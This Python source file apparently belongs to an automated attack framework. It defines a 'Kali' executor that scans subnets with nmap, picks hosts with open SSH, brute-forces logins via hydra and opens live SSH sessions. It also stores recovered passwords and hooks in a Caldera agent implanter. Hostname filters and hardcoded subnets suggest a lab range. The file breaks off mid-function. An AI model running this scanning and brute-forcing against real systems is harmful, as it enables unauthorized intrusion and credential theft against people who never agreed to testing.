from __future__ import annotations

from collections.abc import Sequence
from datetime import datetime, timezone
import time
import json
from typing import Any, Optional
from uuid import uuid4
import subprocess
import json
import os
import re
import tempfile
from urllib.parse import urlparse
import requests
import logging

from core.interfaces import Executor
from core.types import ActionRecord, ExecutionResult
from state.models import AttackState
from core.constants.actions import ActionFamily
from core.constants.facts import FactKey

from executor.agent_implanter import AgentImplanter

import paramiko
import socket
import xml.etree.ElementTree as ET

logger = logging.getLogger(__name__)


class KaliExecutor(Executor):
    """
    External-phase executor for service scan and session establishment using state-driven credentials.
    """
    executor_name = "kali"

    @staticmethod
    def _detect_local_ip() -> str | None:
        ip = None
        try:
            output = subprocess.check_output("ip route", shell=True).decode()
            match = re.search(r"src (\d+\.\d+\.\d+\.\d+)", output)
            if match:
                ip = match.group(1)
        except Exception:
            ip = None
        if not ip:
            try:
                output = subprocess.check_output("ipconfig", shell=True).decode()
                match = re.search(r"IPv4 Address[. ]*: ([\d.]+)", output)
                if match:
                    ip = match.group(1)
            except Exception:
                ip = None
        return ip

    @staticmethod
    def _normalize_host_id(host_id: str | None) -> str | None:
        if not host_id:
            return None
        return str(host_id).strip().lower()

    @staticmethod
    def _is_self_host(host_id: str | None, local_ip: str | None) -> bool:
        normalized = KaliExecutor._normalize_host_id(host_id)
        if not normalized:
            return False
        if normalized in {"127.0.0.1", "localhost", "::1"}:
            return True
        if local_ip and normalized == KaliExecutor._normalize_host_id(local_ip):
            return True
        return False

    @staticmethod
    def _filter_self_hosts(hosts: list[str], local_ip: str | None) -> list[str]:
        filtered: list[str] = []
        for host in hosts:
            if KaliExecutor._is_self_host(str(host), local_ip):
                logger.debug("[SCAN] Skipping self host: %s", host)
                continue
            filtered.append(host)
        return filtered

    @staticmethod
    def _build_stable_paw(username: str, foothold_host: Any) -> str:
        if not username:
            username = "user"
        host_str = str(foothold_host).strip() if foothold_host else ""
        if host_str:
            if re.fullmatch(r"\d{1,3}(?:\.\d{1,3}){3}", host_str):
                host_suffix = host_str.replace(".", "-")
            else:
                host_suffix = re.sub(r"[^a-zA-Z0-9-]", "-", host_str)
                host_suffix = re.sub(r"-+", "-", host_suffix).strip("-")
        else:
            host_suffix = "unknown"
        if not host_suffix:
            host_suffix = "unknown"
        return f"{username}-{host_suffix.lower()}"

    def _discover_subnet(self, state: AttackState) -> dict:
        import socket
        import platform
        import re
        subnet = state.facts.get(FactKey.SUBNET)
        if subnet:
            return {FactKey.SUBNET: subnet, FactKey.SUBNET_DISCOVERED: True}
        ip = self._detect_local_ip()
        if ip:
            subnet = ip.rsplit('.', 1)[0] + ".0/24"
        else:
            subnet = "192.168.1.0/24"
        if ip:
            logger.debug("[SCAN] Local executor IP detected: %s", ip)
        return {
            FactKey.SUBNET: subnet,
            FactKey.SUBNET_DISCOVERED: True,
            FactKey.LOCAL_HOST_IP: ip,
        }

    def _identify_candidate_hosts(self, state: AttackState) -> dict:
        hosts = state.discovered_hosts if hasattr(state, "discovered_hosts") else []
        local_ip = state.facts.get(FactKey.LOCAL_HOST_IP)
        candidates = []
        for host in hosts:
            # 严格解析你提供的主机结构格式
            # host_id, addresses, services, ...
            host_id = host.get("host_id") if isinstance(host, dict) else getattr(host, "host_id", None)
            if self._is_self_host(str(host_id) if host_id else None, local_ip):
                logger.debug("[SCAN] Skipping self host in candidate discovery: %s", host_id)
                continue
            addresses = host.get("addresses") if isinstance(host, dict) else getattr(host, "addresses", [])
            services = host.get("services") if isinstance(host, dict) else getattr(host, "services", [])
            # 查找 port 22 且 status open 的服务
            ssh_service = None
            for svc in services:
                port = svc.get("port") if isinstance(svc, dict) else getattr(svc, "port", None)
                status = svc.get("status") if isinstance(svc, dict) else getattr(svc, "status", None)
                if port == 22 and status == "open":
                    ssh_service = svc
                    break
            if ssh_service:
                candidates.append({
                    "host_id": host_id,
                    "addresses": addresses,
                    "selected_port": 22,
                    "service": ssh_service,
                    "hostname": host.get("hostname") if isinstance(host, dict) else getattr(host, "hostname", None),
                    "operating_system": host.get("operating_system") if isinstance(host, dict) else getattr(host, "operating_system", None),
                    "tags": host.get("tags") if isinstance(host, dict) else getattr(host, "tags", []),
                    "metadata": host.get("metadata") if isinstance(host, dict) else getattr(host, "metadata", {}),
                })
        candidate_targets = [h["host_id"] for h in candidates if h.get("host_id")]
        logger.info("[SCAN] Candidate targets discovered: count=%s", len(candidate_targets))
        logger.debug("[SCAN] Candidate targets: %s", candidate_targets)
        logger.info(
            "[AI][NMAP_JSON] %s",
            json.dumps(
                {
                    "type": "nmap_scan_result",
                    "candidate_hosts": candidate_targets,
                },
                indent=2,
                default=str,
            ),
        )
        return {
            FactKey.CANDIDATE_HOSTS: candidates,
            "candidate_targets": candidate_targets,
        }

    def __init__(self, enabled: bool = True, caldera_server: str | None = None):
        self._enabled = enabled
        self._ssh_sessions: dict[str, paramiko.SSHClient] = {}
        self._root_shells: dict[str, Any] = {}
        self._web_sessions: dict[str, requests.Session] = {}
        self._web_tokens: dict[str, str] = {}
        resolved_caldera = caldera_server or os.environ.get("CALDERA_SERVER") or ""
        if not resolved_caldera:
            base_url = os.environ.get("CALDERA_BASE_URL")
            if base_url:
                parsed = urlparse(base_url)
                if parsed.hostname:
                    resolved_caldera = parsed.hostname
        self._caldera_host = resolved_caldera or None
        self.agent_implanter = AgentImplanter(
            resolved_caldera,
            self._get_ssh_session,
            ssh_session_registrar=self._register_ssh_session,
        )

    def _get_ssh_session(self, attack_id: str) -> paramiko.SSHClient | None:
        return self._ssh_sessions.get(attack_id)

    def _register_ssh_session(self, attack_id: str, ssh_client: paramiko.SSHClient) -> None:
        self._ssh_sessions[attack_id] = ssh_client

    async def execute(
        self,
        actions: Sequence[ActionRecord],
        state: AttackState,
    ) -> list[ExecutionResult]:
        results: list[ExecutionResult] = []
        if actions:
            logger.debug("[EXECUTOR] Kali")
        for action in actions:
            now = self._utc_now()
            if not self._enabled:
                results.append(self._simulated_result(action, now, "Kali executor disabled."))
                continue

            is_dev = False
            env_name = os.environ.get("ENV") or os.environ.get("ENVIRONMENT")
            if env_name and env_name.lower() in {"dev", "develop", "development"}:
                is_dev = True
            try:
                from config.lab_loader import load_lab_environment
                config_path = os.environ.get("LAB_ENV_CONFIG") or os.path.join(os.path.dirname(__file__), "../config/lab_environment.yaml")
                lab_env = load_lab_environment(config_path)
                if hasattr(lab_env, "environment_name") and str(lab_env.environment_name).lower() in {"dev", "develop", "development", "开发", "开发环境"}:
                    is_dev = True
            except Exception:
                pass

            if action.action_family == ActionFamily.DISCOVER_SUBNET:
                subnet_obs = self._discover_subnet(state)
                summary = f"Subnet discovered: {subnet_obs.get(FactKey.SUBNET)}"
                results.append(self._build_result(
                    action, now, "success", summary, subnet_obs, attack_techniques=[]
                ))
                continue

            if action.action_family == ActionFamily.IDENTIFY_CANDIDATE_HOSTS:
                candidates_obs = self._identify_candidate_hosts(state)
                summary = f"Identified candidate hosts: {candidates_obs.get(FactKey.CANDIDATE_HOSTS)}"
                results.append(self._build_result(
                    action, now, "success", summary, candidates_obs, attack_techniques=[]
                ))
                continue

            if action.action_family == ActionFamily.SCAN_ENVIRONMENT:
                # 推断本机网段
                subnet = state.facts.get(FactKey.SUBNET)
                local_ip = state.facts.get(FactKey.LOCAL_HOST_IP)
                if not subnet:
                    import platform
                    import re
                    try:
                        if platform.system() != "Windows":
                            output = subprocess.check_output("ip route", shell=True).decode()
                            match = re.search(r"src (\d+\.\d+\.\d+\.\d+)", output)
                            if match:
                                local_ip = match.group(1)
                                subnet = local_ip.rsplit('.', 1)[0] + ".0/24"
                        else:
                            output = subprocess.check_output("ipconfig", shell=True).decode()
                            m = re.search(r"IPv4 Address[. ]*: ([\d.]+)", output)
                            if m:
                                local_ip = m.group(1)
                                subnet = local_ip.rsplit('.', 1)[0] + ".0/24"
                    except Exception:
                        subnet = None
                if not subnet:
                    subnet = "192.168.1.0/24"
                if not local_ip:
                    local_ip = self._detect_local_ip()
                if local_ip:
                    logger.debug("[SCAN] Local executor IP detected: %s", local_ip)
                try:
                    subprocess.check_output("nmap --version", shell=True)
                except Exception:
                    summary = "nmap 未安装或不可用，请先安装 nmap。"
                    results.append(self._build_result(action, now, "failed", summary, {FactKey.ENVIRONMENT_SCANNED_CONFIRMED: False}, attack_techniques=[]))
                    continue
                # 第一阶段：主机发现
                if is_dev:
                    subnet = "192.168.153.0/24"
                host_discovery_cmd = ["nmap", "-sn", "-oX", "-", subnet]
                host_discovery_result = subprocess.run(host_discovery_cmd, capture_output=True, text=True, timeout=60)
                if host_discovery_result.returncode != 0:
                    summary = f"Host discovery failed: {host_discovery_result.stderr}"
                    results.append(self._build_result(action, now, "failed", summary, {FactKey.ENVIRONMENT_SCANNED_CONFIRMED: False}, attack_techniques=[]))
                    continue
                # 解析主机
                try:
                    root = ET.fromstring(host_discovery_result.stdout)
                    hosts = []
                    allowed_hostname_keywords = ["victim",]
                    blocked_hostname_keywords = [
                        "server.dns",
                        "jumpbox",
                        "ansible",
                        "router",
                        "attacker",
                        ]
                    for host_elem in root.findall("host"):
                        addr_elem = host_elem.find("address")
                        if addr_elem is None:
                            continue

                        host_addr = addr_elem.get("addr")
                        if not host_addr:
                            continue

                        hostname = ""
                        hostnames_elem = host_elem.find("hostnames")
                        if hostnames_elem is not None:
                            hostname_elem = hostnames_elem.find("hostname")
                            if hostname_elem is not None:
                                hostname = (hostname_elem.get("name") or "").lower()

                        if any(keyword in hostname for keyword in blocked_hostname_keywords):
                            logger.info("[SCAN] Skipping blocked hostname: %s (%s)", hostname, host_addr)
                            continue

                        if not is_dev and not hostname:
                            logger.info("[SCAN] Skipping host without hostname: %s", host_addr)
                            continue

                        if not any(keyword in hostname for keyword in allowed_hostname_keywords):
                            logger.info("[SCAN] Skipping non-victim hostname: %s (%s)", hostname, host_addr)
                            continue

                        hosts.append(host_addr)
                    # for host_elem in root.findall("host"):
                    #     addr_elem = host_elem.find("address")
                    #     if addr_elem is not None:
                    #         host_addr = addr_elem.get("addr")
                    #         if not host_addr:
                    #             continue
                    #         hostname = ""
                    #         hostnames_elem = host_elem.find("hostnames")
                    #         if hostnames_elem is not None:
                    #             hostname_elem = hostnames_elem.find("hostname")
                    #             if hostname_elem is not None:
                    #                 hostname = (hostname_elem.get("name") or "").lower()

                    #         if any(keyword in hostname for keyword in blocked_hostname_keywords):
                    #             logger.info("[SCAN] Skipping blocked hostname: %s (%s)", hostname, host_addr)
                    #             continue
                            
                    #         hosts.append(host_addr)
                except Exception as e:
                    summary = f"Failed to parse host discovery XML: {e}"
                    results.append(self._build_result(action, now, "failed", summary, {FactKey.ENVIRONMENT_SCANNED_CONFIRMED: False}, attack_techniques=[]))
                    continue
                if is_dev:
                    hosts = ["192.168.153.132"]
                hosts = self._filter_self_hosts(hosts, local_ip)
                # 第二阶段：对每个主机扫描常见端口
                common_ports = "22,80,2222,443,3000,8080,5000,8000,8888"
                from core.types import HostRecord, HostService
                host_records = []
                scan_results = {}
                for h in hosts:
                    scan_target = h
                    if is_dev:
                        scan_target = "192.168.153.132"
                    port_scan_cmd = ["nmap", "-p", common_ports, "-oX", "-", scan_target]
                    port_scan_result = subprocess.run(port_scan_cmd, capture_output=True, text=True, timeout=60)
                    if port_scan_result.returncode != 0:
                        continue
                    scan_results[scan_target] = port_scan_result.stdout
                    try:
                        root = ET.fromstring(port_scan_result.stdout)
                        services = []
                        for ports_elem in root.findall("host/ports"):
                            for port_elem in ports_elem.findall("port"):
                                portid = port_elem.get("portid")
                                state_elem = port_elem.find("state")
                                if portid and state_elem is not None and state_elem.get("state") == "open":
                                    port_num = int(portid)
                                    services.append(HostService(
                                        service_name="ssh" if port_num in [22, 2222] else "unknown",
                                        port=port_num,
                                        protocol="tcp",
                                        status="open"
                                    ))
                        if services:
                            host_records.append(HostRecord(
                                host_id=scan_target,
                                addresses=[scan_target],
                                services=services
                            ))
                    except Exception:
                        continue
                # 修复点：无论有无主机，始终写 ENVIRONMENT_SCANNED_CONFIRMED 字段
                env_scanned = True
                summary = f"Environment scan completed. Hosts: {hosts}"
                discovered_hosts = [hr.model_dump() for hr in host_records]
                # 直接生成 CANDIDATE_HOSTS，兼容 IDENTIFY_CANDIDATE_HOSTS 依赖
                candidate_hosts = []
                for host in discovered_hosts:
                    host_id = host.get("host_id")
                    if self._is_self_host(str(host_id) if host_id else None, local_ip):
                        logger.debug("[SCAN] Skipping self host in candidate list: %s", host_id)
                        continue
                    addresses = host.get("addresses", [])
                    services = host.get("services", [])
                    ssh_service = None
                    for svc in services:
                        port = svc.get("port")
                        status = svc.get("status")
                        if port == 22 and status == "open":
                            ssh_service = svc
                            break
                    if ssh_service:
                        candidate_hosts.append({
                            "host_id": host_id,
                            "addresses": addresses,
                            "selected_port": 22,
                            "service": ssh_service,
                            "hostname": host.get("hostname"),
                            "operating_system": host.get("operating_system"),
                            "tags": host.get("tags", []),
                            "metadata": host.get("metadata", {}),
                        })
                candidate_targets = [h["host_id"] for h in candidate_hosts if h.get("host_id")]
                logger.info("[SCAN] Candidate targets discovered: count=%s", len(candidate_targets))
                logger.debug("[SCAN] Candidate targets: %s", candidate_targets)
                observations = {
                    FactKey.ENVIRONMENT_SCANNED_CONFIRMED: env_scanned,
                    FactKey.ENVIRONMENT_SCAN_RESULT: scan_results,
                    FactKey.SUBNET: subnet,
                    FactKey.LOCAL_HOST_IP: local_ip,
                    "discovered_hosts": discovered_hosts,
                    FactKey.CANDIDATE_HOSTS: candidate_hosts,
                    "candidate_targets": candidate_targets,
                }
                results.append(self._build_result(
                    action, now, "success", summary, observations, attack_techniques=[]
                ))
                continue

            if action.action_family == ActionFamily.SELECT_TARGET:
                candidates = state.facts.get(FactKey.CANDIDATE_HOSTS, [])
                local_ip = state.facts.get(FactKey.LOCAL_HOST_IP)
                selected = None
                if not candidates:
                    summary = "No candidate hosts available."
                    observations = {
                        FactKey.SELECTED_TARGET: None,
                        FactKey.TARGET_SELECTED_CONFIRMED: False,
                    }
                    results.append(self._build_result(
                        action, now, "failed", summary, observations, attack_techniques=[]
                    ))
                    continue
                for candidate in candidates:
                    host_id = candidate.get("host_id") if isinstance(candidate, dict) else candidate
                    if self._is_self_host(str(host_id) if host_id else None, local_ip):
                        logger.debug("[SELECT_TARGET] Skipping self target: %s", host_id)
                        continue
                    selected = candidate
                    break
                if not selected:
                    summary = "No valid non-self targets available."
                    logger.info("[SELECT_TARGET] No valid non-self targets available")
                    observations = {
                        FactKey.SELECTED_TARGET: None,
                        FactKey.TARGET_SELECTED_CONFIRMED: False,
                    }
                    results.append(self._build_result(
                        action, now, "failed", summary, observations, attack_techniques=[]
                    ))
                    continue
                summary = f"Selected target: {selected}"
                selected_host_id = selected.get("host_id") if isinstance(selected, dict) else selected
                logger.info("[SELECT_TARGET] Selected target: %s", selected_host_id)
                observations = {
                    FactKey.SELECTED_TARGET: selected,
                    FactKey.TARGET_SELECTED_CONFIRMED: True,
                }
                results.append(self._build_result(
                    action, now, "success", summary, observations, attack_techniques=[]
                ))
                continue

            if action.action_family == ActionFamily.BRUTEFORCE_LOGIN:
                target = action.target_host_id or state.facts.get(FactKey.SELECTED_TARGET)
                candidate_hosts = state.facts.get(FactKey.CANDIDATE_HOSTS, [])
                resolved_target = None
                if isinstance(target, dict):
                    resolved_target = target
                elif isinstance(target, str):
                    for cand in candidate_hosts:
                        if isinstance(cand, dict) and cand.get("host_id") == target:
                            resolved_target = cand
                            break
                    if not resolved_target:
                        resolved_target = {"host_id": target, "addresses": [target]}
                elif candidate_hosts:
                    resolved_target = candidate_hosts[0]

                if not isinstance(resolved_target, dict):
                    summary = "BRUTEFORCE_LOGIN missing target host."
                    observations = {
                        "bruteforce_attempted": False,
                        "valid_credential": False,
                        "session_established": False,
                        "bruteforce_failed": True,
                    }
                    results.append(self._build_result(
                        action, now, "failed", summary, observations, attack_techniques=[]
                    ))
                    continue

                addresses = resolved_target.get("addresses", [])
                connect_host = addresses[0] if addresses else resolved_target.get("host_id")
                local_ip = state.facts.get(FactKey.LOCAL_HOST_IP)
                if self._is_self_host(str(connect_host) if connect_host else None, local_ip):
                    summary = f"BRUTEFORCE_LOGIN skipped for self target {connect_host}."
                    logger.info(
                        "[BRUTEFORCE] Skipping self target %s due to self-target protection",
                        connect_host,
                    )
                    observations = {
                        "bruteforce_attempted": False,
                        "bruteforce_skipped": True,
                        "skipped_reason": "self_target_protection",
                        "self_target": connect_host,
                    }
                    results.append(self._build_result(
                        action, now, "ok", summary, observations, attack_techniques=[]
                    ))
                    continue
                results.append(self._execute_access_module(action, now, state, resolved_target))
                continue

            else:
                summary = "Action not handled by Kali executor."
                results.append(self._build_result(
                    action, now, "failed", summary, {"handled": False, "error": summary}, attack_techniques=[]
                ))
        return results

    @staticmethod
    def _resolve_target_candidate(state: AttackState, target: object) -> dict | None:
        candidate_hosts = state.facts.get(FactKey.CANDIDATE_HOSTS, [])
        if isinstance(target, dict):
            return target
        if isinstance(target, str):
            for cand in candidate_hosts:
                if isinstance(cand, dict) and cand.get("host_id") == target:
                    return cand
            return {"host_id": target, "addresses": [target]}
        if isinstance(candidate_hosts, list) and candidate_hosts:
            first = candidate_hosts[0]
            if isinstance(first, dict):
                return first
            if isinstance(first, str):
                return {"host_id": first, "addresses": [first]}
        return None

    @staticmethod
    def _resolve_access_module(parameters: dict[str, Any]) -> str:
        module_name = parameters.get("access_module") or parameters.get("strategy") or "bruteforce"
        return str(module_name).strip().lower()

    def _execute_access_module(
        self,
        action: ActionRecord,
        now: datetime,
        state: AttackState,
        resolved_target: dict[str, Any],
    ) -> ExecutionResult:
        parameters = action.parameters or {}
        module_name = self._resolve_access_module(parameters)
        if module_name != "bruteforce":
            summary = f"Unsupported access module: {module_name}."
            observations = {
                "access_module": module_name,
                "access_module_supported": False,
                "bruteforce_attempted": False,
                "valid_credential": False,
                "session_established": False,
            }
            return self._build_result(action, now, "failed", summary, observations, attack_techniques=[])
        return self._execute_bruteforce_login_module(action, now, state, resolved_target, parameters)

    @staticmethod
    def _extract_foothold_password(state: AttackState) -> str | None:
        credential = state.facts.get("valid_credential") or state.facts.get("credential")
        if isinstance(credential, dict):
            password = credential.get("password")
            if password is not None:
                return str(password)
        return None

    @staticmethod
    @staticmethod
    def _run_ssh_command(
        ssh: paramiko.SSHClient,
        command: str,
        timeout: int = 10,
    ) -> tuple[bool, str, str]:
        try:
            _, stdout, stderr = ssh.exec_command(command, timeout=timeout)
            out_text = stdout.read().decode(errors="ignore") if stdout else ""
            err_text = stderr.read().decode(errors="ignore") if stderr else ""
            exit_status = stdout.channel.recv_exit_status() if stdout and stdout.channel else 0
            return exit_status == 0, out_text, err_text
        except Exception as exc:
            return False, "", str(exc)

    def _execute_bruteforce_login_module(
        self,
        action: ActionRecord,
        now: datetime,
        state: AttackState,
        resolved_target: dict[str, Any],
        parameters: dict[str, Any],
    ) -> ExecutionResult:
        port = parameters.get("port") or resolved_target.get("selected_port") or 22
        usernames = parameters.get("usernames")
        passwords = parameters.get("passwords")
        tier = parameters.get("tier")
        threads = parameters.get("threads")
        rate_limit = parameters.get("rate_limit")
        addresses = resolved_target.get("addresses", [])
        connect_host = addresses[0] if addresses else resolved_target.get("host_id")

        threads_value = int(threads) if str(threads).isdigit() else 1
        rate_limit_value: int | None = None
        if str(rate_limit).isdigit():
            rate_limit_value = int(rate_limit)

        logger.debug(
            "[BRUTEFORCE] target host=%s port=%s tier=%s",
            connect_host,
            port,
            tier,
        )
        logger.debug(
            "[BRUTEFORCE] controls threads=%s rate_limit=%s",
            threads_value,
            rate_limit_value,
        )
        if isinstance(usernames, list):
            logger.debug("[BRUTEFORCE] username_count=%s", len(usernames))
        if isinstance(passwords, list):
            logger.debug("[BRUTEFORCE] password_count=%s", len(passwords))

        if not connect_host:
            summary = "BRUTEFORCE_LOGIN missing connect_host."
            observations = {
                "access_module": "bruteforce",
                "bruteforce_attempted": False,
                "valid_credential": False,
                "session_established": False,
                "bruteforce_failed": True,
            }
            return self._build_result(action, now, "failed", summary, observations, attack_techniques=[])

        if not isinstance(usernames, list) or not usernames:
            summary = "BRUTEFORCE_LOGIN requires usernames list."
            observations = {
                "access_module": "bruteforce",
                "bruteforce_attempted": False,
                "valid_credential": False,
                "session_established": False,
                "bruteforce_failed": True,
            }
            return self._build_result(action, now, "failed", summary, observations, attack_techniques=[])

        password_list = passwords if isinstance(passwords, list) and passwords else None

        if not password_list:
            summary = "BRUTEFORCE_LOGIN requires passwords list or supported strategy."
            observations = {
                "access_module": "bruteforce",
                "bruteforce_attempted": False,
                "valid_credential": False,
                "session_established": False,
                "bruteforce_failed": True,
            }
            return self._build_result(action, now, "failed", summary, observations, attack_techniques=[])

        tier_number = int(tier) if str(tier).isdigit() else 1
        max_attempts = self._max_attempts_for_tier(tier_number)
        usernames, password_list, truncated = self._cap_bruteforce_lists(
            usernames, password_list, max_attempts
        )
        total_attempts = len(usernames) * len(password_list)

        logger.info(
            "[BRUTEFORCE] Tier %s started: usernames=%s passwords=%s total_attempts=%s",
            tier_number,
            len(usernames),
            len(password_list),
            total_attempts,
        )
        logger.debug(
            "[BRUTEFORCE] Tier settings: usernames=%s passwords=%s total_attempts=%s truncated=%s",
            len(usernames),
            len(password_list),
            total_attempts,
            truncated,
        )
        if truncated:
            logger.debug("[BRUTEFORCE] Truncated credential sets to enforce bounded attempts")

        user_path = None
        pass_path = None
        try:
            user_path = self._write_temp_list(usernames, suffix="users")
            pass_path = self._write_temp_list(password_list, suffix="passwords")
            success, username, password, message, attempts, failure_reason = self._run_hydra(
                host=connect_host,
                port=int(port),
                user_file=user_path,
                pass_file=pass_path,
                total_attempts=total_attempts,
                threads=threads_value,
                rate_limit=rate_limit_value,
            )
        finally:
            for path in [user_path, pass_path]:
                if path and os.path.exists(path):
                    try:
                        os.remove(path)
                    except Exception:
                        pass

        logger.debug("[BRUTEFORCE] result success=%s message=%s", success, message)
        if success:
            logger.debug(
                "[BRUTEFORCE] Valid credentials found username=%s password=%s",
                username,
                self._mask_secret(password),
            )
            logger.info("[BRUTEFORCE] Tier %s succeeded", tier_number)
        else:
            logger.info("[BRUTEFORCE] Tier %s failed", tier_number)

        live_session_success = False
        live_ssh_client: paramiko.SSHClient | None = None
        ssh_msg: str | None = None
        if success and username and password:
            logger.debug(
                "[KALI][BRUTEFORCE] Valid credential found for %s, creating live SSH session",
                connect_host,
            )
            live_session_success, _, ssh_msg, _, live_ssh_client = self._try_ssh_login(
                connect_host,
                [{"username": username, "password": password}],
                port=int(port),
            )
            if live_session_success and live_ssh_client is not None:
                self._register_ssh_session(state.attack_id, live_ssh_client)
                logger.debug(
                    "[KALI][BRUTEFORCE] Live SSH session stored for attack_id=%s",
                    state.attack_id,
                )
            else:
                logger.debug(
                    "[KALI][BRUTEFORCE] Valid credential found but failed to create live SSH session"
                )
                if ssh_msg:
                    logger.debug("[KALI][BRUTEFORCE] Live SSH session error: %s", ssh_msg)

        observations = {
            "access_module": "bruteforce",
            "bruteforce_attempted": True,
            "valid_credential": {
                "host": connect_host,
                "username": username,
                "password": password,
            } if success else None,
            "used_username": username if success else None,
            "used_password": password if success else None,
            "session_established": bool(live_session_success),
            "session_established_confirmed": bool(live_session_success),
            "bruteforce_failed": not bool(success),
            "bruteforce_tier": tier_number,
            "bruteforce_attempts": attempts,
            "bruteforce_failure_reason": failure_reason,
            "tier_exhausted": not bool(success),
            "foothold_established": bool(success),
            FactKey.SESSION_ESTABLISHED_CONFIRMED: bool(live_session_success),
            FactKey.FOOTHOLD_ESTABLISHED: bool(success),
            FactKey.FOOTHOLD_HOST: connect_host if success else None,
            FactKey.FOOTHOLD_METHOD: "ssh_bruteforce" if success else None,
        }
        observations["bruteforce_result"] = {
            "tier": tier_number,
            "attempts": attempts,
            "tier_exhausted": not bool(success),
            "valid_credential": observations.get("valid_credential"),
        }
        if success:
            observations["has_foothold"] = True
            observations["command_execution_available"] = bool(live_session_success)
            observations["ssh_session_available"] = bool(live_session_success)
            if username and password:
                observations["discovered_credentials"] = {
                    "host": connect_host,
                    "username": username,
                    "password": password,
                }
                observations["credential"] = {
                    "username": username,
                    "password": password,
                }
        else:
            observations["bruteforce_tier_failed"] = tier_number
            if tier_number >= 2:
                observations["bruteforce_exhausted"] = True
                observations["exhausted_ssh_host"] = connect_host
                logger.info("[BRUTEFORCE] Tier 2 failed; brute-force path exhausted")
            else:
                logger.info("[BRUTEFORCE] Tier 1 failed; awaiting planner decision for Tier 2")

        if success:
            if live_session_success:
                summary = f"SSH brute force successful for {connect_host}:{port}"
            else:
                summary = (
                    f"SSH brute force successful for {connect_host}:{port}, "
                    "but live SSH session creation failed."
                )
        else:
            summary = f"SSH brute force failed for {connect_host}:{port}. {message}"
        status = "success" if success else "failed"
        return self._build_result(action, now, status, summary, observations, attack_techniques=[])

    @staticmethod
    def _is_web_service_confirmed(
        state: AttackState,
        target: dict,
        host_id: str | None,
    ) -> bool:
        if not host_id:
            return False
        port_key = FactKey.open_ports(host_id)
        open_ports = state.facts.get(port_key)
        if isinstance(open_ports, (list, tuple, set)):
            if 80 in open_ports or 443 in open_ports or "80" in open_ports or "443" in open_ports:
                return True
        elif open_ports:
            if str(open_ports) in {"80", "443"}:
                return True

        service = target.get("service")
        if (
            isinstance(service, dict)
            and service.get("status") == "open"
            and str(service.get("port")) in {"80", "443"}
        ):
            return True
        for svc in target.get("services", []):
            if (
                isinstance(svc, dict)
                and svc.get("status") == "open"
                and str(svc.get("port")) in {"80", "443"}
            ):
                return True
        return False

    def _resolve_web_base_url(self, state: AttackState, target: dict) -> str | None:
        host_id = target.get("host_id")
        addresses = target.get("addresses", [])
        host = addresses[0] if addresses else host_id
        if not host:
            return None

        port = 80
        scheme = "http"
        service = target.get("service")
        if isinstance(service, dict) and str(service.get("port")) in {"80", "443"}:
            port = int(service.get("port"))
        else:
            for svc in target.get("services", []):
                if isinstance(svc, dict) and str(svc.get("port")) in {"80", "443"}:
                    port = int(svc.get("port"))
                    break

        port_key = FactKey.open_ports(host_id) if host_id else None
        open_ports = state.facts.get(port_key) if port_key else None
        if isinstance(open_ports, (list, tuple, set)) and 443 in open_ports:
            port = 443
        elif open_ports and str(open_ports) == "443":
            port = 443

        if port == 443:
            scheme = "https"

        return f"{scheme}://{host}:{port}"

    @staticmethod
    def _extract_credentials_from_payload(payload: object) -> list[dict[str, str]]:
        records: list[object] = []
        if isinstance(payload, list):
            records = payload
        elif isinstance(payload, dict):
            for key in ("users", "data", "results"):
                if isinstance(payload.get(key), list):
                    records = payload.get(key) or []
                    break

        credentials: list[dict[str, str]] = []
        for record in records:
            if not isinstance(record, dict):
                continue
            username = record.get("username") or record.get("email")
            password = record.get("password")
            if username and password is not None:
                credentials.append({"username": str(username), "password": str(password)})
        return credentials

    @staticmethod
    def _get_lab_scan_targets(state: AttackState) -> list[str]:
        # Helper to determine lab scan targets from state or fallback
        for key in ("lab_target", "target_scope"):
            val = state.metadata.get(key) or state.facts.get(key)
            if val:
                if isinstance(val, str):
                    return [val]
                if isinstance(val, list):
                    return val
        # Fallback: use a safe lab default (e.g., "10.0.0.0/24")
        return ["10.0.0.0/24"]

    @staticmethod
    def _parse_nmap_xml_hosts_ports(nmap_result: Any) -> tuple[list[str], dict[str, list[int]]]:
        # Parse nmap XML and extract discovered hosts and open ports per host
        hosts = []
        ports_per_host = {}
        if not isinstance(nmap_result, dict) or "xml" not in nmap_result:
            return hosts, ports_per_host
        xml = nmap_result["xml"]
        try:
            root = ET.fromstring(xml)
            for host_elem in root.findall("host"):
                addr_elem = host_elem.find("address")
                if addr_elem is not None:
                    host_addr = addr_elem.get("addr")
                    if host_addr:
                        hosts.append(host_addr)
                        ports = []
                        for ports_elem in host_elem.findall("ports"):
                            for port_elem in ports_elem.findall("port"):
                                portid = port_elem.get("portid")
                                state_elem = port_elem.find("state")
                                if portid and state_elem is not None and state_elem.get("state") == "open":
                                    ports.append(int(portid))
                        ports_per_host[host_addr] = ports
        except Exception:
            pass
        return hosts, ports_per_host

            # Remove duplicated old ssh_login code block

    @staticmethod
    def _run_nmap(target: Optional[str]) -> Any:
        if not target:
            return {"error": "No target specified"}
        try:
            result = subprocess.run(
                ["nmap", "-p-", "-oX", "-", target],
                capture_output=True, text=True, timeout=60
            )
            if result.returncode == 0:
                return {"xml": result.stdout}
            else:
                return {"error": result.stderr}
        except Exception as e:
            return {"error": str(e)}

    @staticmethod
    def _is_port_open(nmap_result: Any, port: int) -> bool:
        """
        Parse nmap XML and return True if the given port is open.
        """
        if not isinstance(nmap_result, dict) or "xml" not in nmap_result:
            return False
        xml = nmap_result["xml"]
        try:
            root = ET.fromstring(xml)
            for host in root.findall("host"):
                for ports in host.findall("ports"):
                    for port_elem in ports.findall("port"):
                        portid = port_elem.get("portid")
                        if portid and int(portid) == port:
                            state_elem = port_elem.find("state")
                            if state_elem is not None and state_elem.get("state") == "open":
                                return True
            return False
        except Exception:
            return False

    @staticmethod
    def _try_ssh_login(host, credentials, port=22):
        """
        Try each credential in the list. Each credential can be a dict or tuple.
        Returns (success, username, message, password). Never exposes password in message.
        Enhanced: logs all tried usernames and errors for debugging.
        """
        # 先检测端口是否开放
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(2)
        try:
            result = sock.connect_ex((host, port))
            if result != 0:
                msg = f"Port {port} not open on {host}, skipping SSH login."
                logger.debug("%s", msg)
                return False, None, msg, None, None
        except Exception as e:
            msg = f"Port check failed: {e}"
            logger.debug("%s", msg)
            return False, None, msg, None, None
        finally:
            sock.close()

        masked_credentials = []
        for cred in credentials:
            if isinstance(cred, dict):
                masked_credentials.append(
                    {"username": cred.get("username"), "password": "***"}
                )
            elif isinstance(cred, (list, tuple)) and len(cred) == 2:
                masked_credentials.append([cred[0], "***"])
